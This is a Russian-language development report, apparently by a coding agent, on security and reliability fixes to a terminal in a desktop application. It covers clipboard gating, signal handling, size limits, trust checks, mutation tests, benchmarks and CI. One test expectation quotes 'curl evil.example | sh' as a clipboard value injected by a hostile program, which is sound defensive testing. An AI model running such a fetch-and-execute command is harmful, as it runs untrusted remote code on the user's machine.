# Этап 3, шаг 12: исправления по второй проверке (B)

Дата: 2026-12-01. Ветка `s3-review-b`. Находки — `docs/plans/stage-3/review-b-findings.md` (17 штук, номера ниже — их), решения и где их менять — `docs/decisions/0063-review-b-fixes.md`. Требования: REL-1, AR-3, AR-4, SEC-2, SEC-5, RUN-1, RUN-2.

## Первым пунктом: общие места с соседями

- **Контракт (WIT) не менялся**, `third_party` не менялся.
- **Ядро, `crates/core/src/processes/terminal.rs` и `child.rs`** — узко, только конец сеанса терминала: `Terminal::groups` (теперь группа программы и группа переднего плана), новые `Terminal::still_in_session` и `in_session`, в `Child::finish_hang_up` — сверка с сеансом перед `SIGKILL`. Обычные процессы (`kill_group`, `kill_after`, `SILENCE`, `GRACE`) не тронуты: их мягкое завершение (SIGTERM, пауза, SIGKILL) делает ветка `s3-review-a`; при слиянии конфликт возможен только в `finish_hang_up` (10 строк). Тесты ядра: `processes::tests_terminal` — два прежних теста о «всём сеансе» переписаны под новое правило (`rel1_a_shell_that_ignores_the_hang_up_and_its_foreground_end_with_the_tab`; тест `rel1_a_child_that_ignores_the_hang_up_goes_with_its_shell` удалён — он утверждал прежнее решение `0055`), добавлены два.
- **`webcyclone-view-api`** (`views.rs`): паника команды или обработчика клавиш вида ловится внутри обновления вида; новый код `native-views.failed` (`view_api::FAILED`, в `core::ErrorCode` не вносился — ядро его не пишет). Строка в `GUIDE.md`.
- **Настройка терминала** `terminal.programs-write-the-clipboard` (страница Terminal в Settings). После слияния `main` (шаг 11, `0061`) она лежит рядом с настройками шага 11 в `crates/builtin/terminal/src/settings.rs`: константа `PROGRAMS_WRITE_THE_CLIPBOARD`, поле `Settings::programs_write_the_clipboard`, вклад последним в `Settings::contributions`, строка `settings.programs-write-the-clipboard` в разделе `[settings]` `en.toml`; вид читает её из `Shared::settings()`, как остальные. Ничьих имён не менял; тесты шага 11 (`settings::tests::run1_the_settings_and_their_defaults`, `settings_window::ui6_run1_git1_…`) дополнены одной строкой ожидания и поиском «osc 52».
- `crates/builtin/clippy.toml` (+56 методов `gpui::App`, всего 69), `crates/app/tests/policy/main.rs` (+1 строка), `docs/backlog.md` (+3 строки в конце), `crates/app/tests/application/main.rs` (+2 строки), `played_shells.rs` (передний план и отказ записи для тестов).

## Находка → правка → тест → что говорит тест без правки

Каждая правка проверена мутацией: временная замена строки продукта прежним поведением (скрипт — `…/scratchpad/mutations.py`, файл возвращался с новым временем), прогон названного теста. **23 мутации, все пойманы**; в первом прогоне не пойманы три — тесты усилены: 1a (паника модели ловилась оградой — тест теперь требует, чтобы вкладка не сломалась), 7 (тест читал закомментированную строку ограды), 10b (кадров было меньше, чем нужно кэшу, чтобы отпустить поколение). Наборы: `terminal` = `-p webcyclone-builtin-terminal`, `application`/`policy` = `-p webcyclone-app --test …`, `core` = `-p webcyclone-core`, `npm` = `-p webcyclone-builtin-npm`, `view-api` = `-p webcyclone-view-api`.

| № | Правка (`0063`) | Тест | Без правки (мутация → сообщение) |
| --- | --- | --- | --- |
| 1 | `link_at` проверяет клетку по размеру модели | `terminal session::tests::rel1_a_cell_the_model_does_not_have_is_no_link` | без проверки → `the model panicked at a cell it does not have (4:0): the main thread would end` |
| 1 | отложенные изменения делаются без ожидания вывода | `terminal session::tests::rel1_ar4_a_new_size_is_made_by_the_task_without_waiting_for_output` | без `serve` по сигналу → `the size waited for output, which a silent program never writes`, `left: 4, right: 9` |
| 1 | то же в приложении: растяжение панели под замком модели, Cmd над последней клеткой | `application terminal_safety::rel1_cmd_over_a_cell_of_a_size_the_model_did_not_make_yet` | без проверки → `Cmd over the last cell of a grid the model does not have yet panicked` (до правок вообще — паника `alacritty_terminal storage.rs:221`) |
| 1, REL-1 | паника модели ломает вкладку | `terminal session::tests::rel1_a_panic_of_the_model_breaks_the_tab_not_the_application` (широкая буква в сетке из 1 столбца) | без `catch_unwind` → `a panic of the model left the task of the tab: in the application it ends every project` |
| 1, REL-1 | паника команды и клавиш вида остаётся в виде | `view-api views::tests::rel1_a_panic_of_a_view_stays_in_the_view` | без `catch_unwind` → `a panic of the view left its command: in the application it ends every project` |
| 2 | ≤ 30 знаков на клетку в кадре | `application terminal_safety::ar4_rel1_the_output_cannot_make_the_frame_or_the_memory_grow_without_end` | все знаки → `a cell draws Some(100000) marks` |
| 3, SEC-5 | OSC 52 только по настройке | `application terminal_safety::sec5_programs_write_the_clipboard_only_when_the_setting_lets_them` | всегда можно → `a program replaced the clipboard of the user`, `left: Some("curl evil.example \| sh")` |
| 4 | закрытая вкладка дочитывает конец программы | `application terminal_safety::rel1_a_closed_tab_reads_the_end_of_its_program` | задача отбрасывается → `the ends of the programs of closed tabs were never read: the core keeps their pseudoterminals`, `left: 6, right: 0` |
| 5 | `SIGHUP`/`SIGKILL` — оболочке и переднему плану | `core processes::tests_terminal::run1_rel1_the_jobs_the_user_let_go_of_outlive_the_tab` (`nohup` в `sh`, `&!` и `disown` в `zsh` живут; простое задание — нет); `…::rel1_a_shell_that_ignores_the_hang_up_and_its_foreground_end_with_the_tab` | весь сеанс, как в `0055` → `the job of nohup ended with the tab` |
| 6 | «запускается» до ожидания терминала | `application npm::run2_two_enters_on_a_script_run_it_once` | без отметки → `2 programs run for one script` |
| 7, AR-3 | ограда `gpui::App` + тест полноты | `policy gpui_fence::ar3_every_method_of_app_is_fenced_or_allowed_with_a_reason` | `key_bindings` убран из ограды → `GPUI has methods of App that crates/builtin/clippy.toml neither forbids nor this test allows: ["key_bindings"]…`; Clippy проверен на контроле: вызов `cx.activate`/`std::fs::read` в виде — ошибка, имя, которого нет в GPUI, — предупреждение `does not refer to a reachable function` |
| 8 | OSC режется на 1 МиБ | `terminal limits::tests::rel1_an_osc_sequence_is_cut_at_its_limit_and_ends` (+ два теста правила начала и заголовка) | без обрыва → `the parser got 3145748 bytes of an OSC of 3145748` |
| 9 | имена объекта JSON — через указатель | `npm json::tests::rel1_an_object_of_many_names_takes_no_square_time` (100 000 имён, предел 10 с) | линейный поиск → `100000 names took 22.1s: the search for a name that came before is quadratic` |
| 9 | `package.json` > 1 МБ не разбирается | `npm package::tests::run2_a_package_json_over_the_limit_is_not_read` | без предела → `a file of 1048625 bytes was read` |
| 10 | ≤ 64 новых кластера на кадр | тест находки 2 | без бюджета → `one frame shaped 576 new clusters` |
| 10 | два поколения кэша | тест находки 2 | без вытеснения → `the cache of the window keeps 16770 clusters` |
| 11, AR-4 | перекладка — в задаче вкладки | `application terminal_safety::ar4_the_frame_does_not_reflow_the_scrollback`; `terminal …::rel1_ar4_a_new_size_is_made_by_the_task…` | `resize` = прежний `change(Resize)` → `the frame made the new size of the model itself`, `left: Some(20), right: Some(8)` |
| 12 | заголовок ≤ 1 КиБ | тест находки 2; `terminal limits::tests::rel1_a_title_is_cut_before_a_character` | предел OSC вместо заголовочного → `a title of 8193 bytes` |
| 13 | вопрос при закрытии вкладки с программой | `application terminal_safety::run1_a_tab_with_a_running_program_asks_before_it_closes` | без вопроса → `closed at once`, `left: ["Local*"]` |
| 14, SEC-2 | восстановленный терминал недоверенного проекта ждёт | `application terminal_safety::sec2_a_restored_terminal_of_an_untrusted_project_waits_for_the_user`; показ пользователем и доверенный проект — `…::sec2_the_user_shows_the_terminal_of_an_untrusted_project`, `…::sec2_a_restored_terminal_of_a_trusted_project_starts` | старт как раньше → `a shell started by itself` |
| 15 | `SIGKILL` — только группам, что ещё в сеансе | `core processes::tests_terminal::rel1_the_second_signal_goes_only_to_groups_still_in_the_session` | без сверки → `a group of another session would get SIGKILL`, `left: [73696, 73697], right: [73696]` |
| 16, SEC-5 | адрес ссылки под экраном | `application terminal_safety::sec5_the_address_of_a_link_is_shown_under_the_screen` | без адреса → `the address is not shown: ""` |
| 17 | отказ вставки сказан | `application terminal_safety::run1_a_paste_the_program_does_not_take_is_said` | без строки → `nothing said: ""` |

Сырые результаты — `…/scratchpad/s3/review-b/probes/mutations-1.json` (первый прогон, 23), `mutations-2.json` (шесть повторов после усиления), `mutations-3.json` (1e с явным сообщением).

## Замеры до и после (находки 2, 10, 11)

Тем же способом, что в пробе: режим `review` программы `crates/app/examples/terminal` (временная копия — в scratchpad, не в репозитории), настоящее окно без фокуса, `-NSAppSleepDisabled YES`, процесс по PID, отладочная сборка с `opt-level = 3` у `alacritty_terminal`, `vte` и плагина терминала (`cargo --config 'profile.dev.package.<крейт>.opt-level=3'`), GPUI оптимизирован всегда. Числа — время `Window::draw` всего окна, мс; машина загружена соседними станциями: при замерах «после» load average 5–15, при замерах «до» нагрузку не записывал.

| Находка | Нагрузка | До | После |
| --- | --- | --- | --- |
| 2 | 1 клетка, 1 000 000 знаков | первый кадр 240–246, второй 136 | 1,6–2,0 |
| 2 | 20 клеток × 200 000 знаков (8 МБ вывода) | 973, затем **511–531 каждый кадр**; RSS +490 МБ | 4,5, затем 1,3–1,6; RSS +30 МБ |
| 10 | 60 кадров, каждый — экран 143×8 новых кластеров (иероглиф + знак) | медиана 32–40, до 125; RSS +120 МБ | медиана 6,5–16,1 (фон без вывода в тех же прогонах 1–7), до 36; RSS +45–67 МБ (атлас GPUI) |
| 11 | 5 вкладок × 11 000 строк, смена шрифта 13→12→11→13→10, первый кадр после неё | 56,7 / 21,4 / 14,0 / 17,6 (и 67,9 / 16,4 / 16,9 / 16,5 во втором прогоне) | 13,4 / 3,3 / 2,0 / 2,8 |
| 4 | 30 вкладок открыть и закрыть: дескрипторы, `ptmx` | (13, 5) → (43, 35) → **(43, 35)** | (9, 1) → (39, 31) → **(9, 1)** |

Сырые выводы — `…/scratchpad/s3/review-b/probes/work-*-out.txt` (до) и `after-*-out.txt` (после). Бюджет новых кластеров: 128 давали медиану 10–15 мс, 64 — 6,5–16 (шум машины больше разницы); оставлено 64.

## Гипотезы 13, 14, 15: что подтверждено

| № | Чем проверено | Итог |
| --- | --- | --- |
| 13 | Тест `terminal_safety::run1_a_tab_with_a_running_program_asks_before_it_closes` при мутации «без вопроса»: Cmd+W при программе на переднем плане закрывает вкладку сразу | Закрытие без вопроса подтверждено; потеря данных конкретной программой (`vim` при выходе за 30 мс) — **не проверено** (личные файлы редактора не трогал) |
| 14 | Тест `terminal_safety::sec2_a_restored_terminal_of_an_untrusted_project_waits_for_the_user` при мутации «как раньше»: восстановленное место с терминалом запускает оболочку в недоверенном проекте без действия пользователя | Подтверждено (оболочка стартует сама). Что именно выполнят файлы оболочки владельца (подсказка с git и `core.fsmonitor`) — **не проверено**: файлы владельца не читаются |
| 15 | Повторное использование номера группы за 500 мс не воспроизводится (нужен круг 99 999 номеров); правка по коду. Тест `rel1_the_second_signal_goes_only_to_groups_still_in_the_session`: группа другого сеанса (процесс теста с `process_group(0)`) в списке на `SIGKILL` отсеивается | Гипотеза осталась гипотезой; защита проверена тестом на подставленной чужой группе |

## Что не исправлено и почему

- **Паника в `render`/`paint` любого нативного вида** роняет процесс: GPUI зовёт их из функций `extern "C"`, оградить можно только в GPUI (правка форка, список закрыт). Огорожены: модель терминала (обе нити), команды и клавиши всех видов (`view_api`), обработчики мыши и расчёт кадра терминала. Строка backlog.
- **Вопрос при закрытии проекта и выходе**, если в терминале идёт программа: вопрос ядра знает только документы, узкого пути нет — нужна точка контракта. Строка backlog, вопрос владельцу.
- **Атлас глифов GPUI** растёт с каждым новым глифом — внутри GPUI. Строка backlog.
- **TOCTOU сверки группы** (находка 15): между проверкой «группа в сеансе» и сигналом — микросекунды; безопасного вызова «сигнал группе, если она в сеансе» нет.
- Находка 1 в настоящем окне после правки не прогонялась тем же способом (принудительный замок модели в настоящем окне — та же цепочка, что в тесте приложения `terminal_safety::rel1_cmd_over_…`, который до правки падал паникой `alacritty_terminal`, после — проходит).

## Вопросы владельцу

1. **Конец сеанса** (вопрос 21 `0050`; меняет `0055`): сделано «как в обычных терминалах» — `SIGHUP` оболочке и переднему плану, `SIGKILL` через 500 мс им же, если они ещё в сеансе; `nohup`/`disown`/`&!` переживают вкладку. Рекомендация задания «`SIGHUP` всем группам сеанса» не выбрана: она убивает задания `disown` и `&!`, а цель была — чтобы они жили. Оставить так?
2. **OSC 52** выключен по умолчанию, настройка включает. Оставить умолчание?
3. **Вопрос при закрытии вкладки** с программой на переднем плане — строкой под экраном (Enter/та же команда — закрыть, другая клавиша — оставить). Нужен ли такой же вопрос при закрытии проекта и выходе (тогда — точка контракта «плагину есть что терять»)?
4. **Недоверенный проект**: восстановленное окно терминала ждёт клавишу или щелчок. Подходит?
5. **Числа** (`0063`, раздел 5): OSC 1 МиБ, заголовок 1 КиБ, знаков в клетке 30, кэш глифов 4096 в поколении, 64 новых кластера на кадр, `package.json` 1 МБ. Подходят?
6. **Ограда AR-3**: буфер обмена (`read_from_clipboard`, `write_to_clipboard`) плагинам с видами разрешён — терминалу он нужен для Copy и Paste. Или вынести буфер в службу ядра (`ViewHost`) и закрыть оградой?
7. **Паника в `render`/`paint`** нативного вида: нужна ли правка форка GPUI (поймать панику элемента в кадре), или достаточно огороженного?

## CI

До слияния с `main` (`87fb4e5`): `sh scripts/ci.sh` №1 — упали 7 тестов `lsp acceptance::*` на загрузке пакета TypeScript в свежий `target` (`curl: (56) Failure writing output…`, «the program curl is not installed» у первого — гонка параллельных загрузок; ловушка памяти «fresh-target lsp downloads fail once»), nextest остановился на 606 из 2009; №2 — `ci.sh: all steps passed`, 2009 тестов прошли, 10 пропущены.

Слияние `main` (`51833dd`, шаг 11 — клавиши, настройки, замеры): конфликты в `crates/builtin/terminal/src/lib.rs` (импорты), `views/mod.rs` (`start_waiting` — оболочка теперь по настройкам шага 11, `shell::command(&settings, size)`), `locales/en.toml` (раздел `[settings]` шага 11 и мои строки `[tab]`), `settings_window.rs` (страница Terminal была у обоих). `cargo clippy --workspace --all-targets --locked -- -D warnings` — чисто; наборы `terminal`, `core`, `view-api`, `npm` — 534 из 534; `application` и `policy` — все, кроме ожидания страницы настроек терминала, которое дополнено.

После слияния: `sh scripts/ci.sh` №3 и №4 — упал только `application project_switcher::ui9_the_rows_have_the_branches_of_their_repositories` («a directory that is gone is not chosen», выбрана строка `feature`), он записан нестабильным под нагрузкой в `docs/backlog.md` (2026-11-30 и 2026-12-01); отдельно — проходит; load average 24–41; №5 — `ci.sh: all steps passed`, 2025 тестов прошли, 10 пропущены. Логи — `…/scratchpad/s3/review-b/probes/ci-1.log` … `ci-5.log`.

## Новые зависимости

Нет. `cargo deny --locked check` — в составе `ci.sh` (шаг «dependency policy»), прошёл.

## Что нужно следующим шагам

- Слияние с веткой `s3-review-a`: она меняет завершение обычных процессов в `crates/core/src/processes/child.rs`; моя правка там — только `finish_hang_up` (сверка групп терминала перед `SIGKILL`). Кто сливается вторым — сохраняет обе.
- Приёмка шага 12: ручная проверка владельцем — Cmd+W при `vim` в терминале (вопрос), строка адреса ссылки под экраном, ожидающая вкладка недоверенного проекта после перезапуска, `nohup sleep 300 &` переживает закрытие вкладки.

## Нестабильные тесты (дополнительная задача, после слияния в `main`)

### `application project_switcher::ui9_the_rows_have_the_branches_of_their_repositories` — ошибка теста, исправлена

**Причина.** Поиск списка проектов находит проект и по пути (`ProjectList::found`: сначала совпавшие по имени, потом — по пути; `fuzzy_score` — подпоследовательность букв без учёта регистра). Пути проектов теста лежат во временном каталоге: на этой машине `/private/var/folders/pb/…0000gp/T/.tmpXXXXXX/<имя>`. Буква `g` — из `gp`; если в шести случайных символах `.tmpXXXXXX` есть `o`, а за ней `n` (`e` даёт `feature`, `detached`…), запрос `gone` находит и остальные проекты, и список по правилу выделяет первый, который можно выбрать, — `feature`. Тест ждал «ничего не выбрано». Счёт подпоследовательности на 200 000 случайных имён: **1,4 % прогонов** (≈1 из 70) — отсюда редкие падения у всех станций и «не воспроизвёлся 60 прогонами» шага 11; к нагрузке это отношения не имеет. Продукт прав: выделен проект, найденный по пути, Enter открывает его, а не пропавший каталог.

**Проверка гипотезы шага 11** (`ProjectList::saw` переносит индекс выделенной строки последнего кадра на группы нового запроса). По коду перенос действительно берёт индекс у палитры, чья модель — строки последнего кадра, и применяет его к группам после `find()`. Но в тестах GPUI это окно не наступает: в тестовом режиме GPUI рисует грязные окна в конце каждого прохода эффектов (`gpui-pre app.rs:2281–2294`, `GpuiMode::Test`) — кадр с новым запросом всегда раньше любой задачи, в том числе ответа диска. Тест с задержанным ответом (`look_at_the_disk_with`, ответ после ввода запроса и до следующего шага) это подтвердил: `saw` пришёл уже с запросом и с выделением кадра нового запроса (временная печать: `query "proj" palette (0,1) pending None`), выделение не сбилось; зёрна 0–30 — 31 из 31. Значит, причиной падения теста гипотеза быть не могла. В приложении кадр рисуется по сигналу экрана, и ответ диска между нажатием и кадром в принципе возможен; тогда выделится строка с прежним местом в новом списке — первая найденная (не по правилу «не проект окна»). Без воспроизведения продукт не менял; тест `ui9_an_answer_of_the_disk_between_a_query_and_its_frame_keeps_the_highlight_of_the_query` оставлен сторожем этого пути (ответ после запроса не сбивает выделение по правилу); строка backlog — переносить выделение по строке, а не по месту, и проверить в настоящем окне.

**Исправление теста.** Все проекты, кроме пропавшего, лежат в `gone-paths/…`: запрос находит их по пути каждый раз, и тест проверяет то, что и хотел, — пропавший каталог не выбирается и не открывается: первым в списке — пропавший (совпал по имени), выделен `feature`, Enter открывает `feature`, пропавшего среди открытых нет.

| Проверка | Итог |
| --- | --- |
| Прежнее ожидание (`chosen == None`, один проект после Enter) на новой раскладке | 3 из 3 падают с тем же сообщением, что в CI: `a directory that is gone is not chosen`, `left: Some("feature — …/gone-paths/feature — feature/ui-9")` |
| Новый тест | проходит; весь `project_switcher` — 9 из 9 |
| Счёт подпоследовательности для путей этой машины | 1,4 % случайных имён `.tmpXXXXXX` (Python, 200 000) |

### `application diff::ar4_show_diff_does_not_wait_for_git` — причина не найдена

Проверено: медленный фильтр репозитория (`sleep 2`) за тест срабатывает **дважды**, оба раза в процессе теста (родитель — исполняемый файл теста: читает `gix` с фильтрами), разница видна через 2,5 с при пределе ожидания 20 с (временная запись запусков фильтра в файл, тест возвращён). Почему под нагрузкой чтения плагина git не кончаются за 20 с — не найдено за отведённое время; код плагина git правит ветка `s3-review-a`, её файлы не трогал. Не исправлено.

### `lsp launched::nav1_the_application_as_run_leaves_it_starts_and_restarts_the_language_server` — причина не найдена

Проверено чтением: у каждого ожидания теста предел 30 с (`Launched::wait_until`), а тест снимался nextest через 180 с — значит, один шаг не вернулся вовсе (кандидаты: `settle` с настоящими нитями сервера, запуск `ps` в `server_processes` под агентами защиты). Нужен настоящий сервер TypeScript; не воспроизводил, не исправлено.

CI этой задачи: `main` (`2867977`) слит (быстрая перемотка, ветка была в нём); `sh scripts/ci.sh` — `ci.sh: all steps passed` с первого прогона, 2026 тестов прошли, 10 пропущены (load average 25–36). После коммита в `main` влита ветка `s3-review-a` (`d2288db`): слита, конфликтов нет (git оставил строку backlog о флаке диффа дважды — лишняя убрана); `sh scripts/ci.sh` — `ci.sh: all steps passed`, 2052 теста прошли, 10 пропущены.
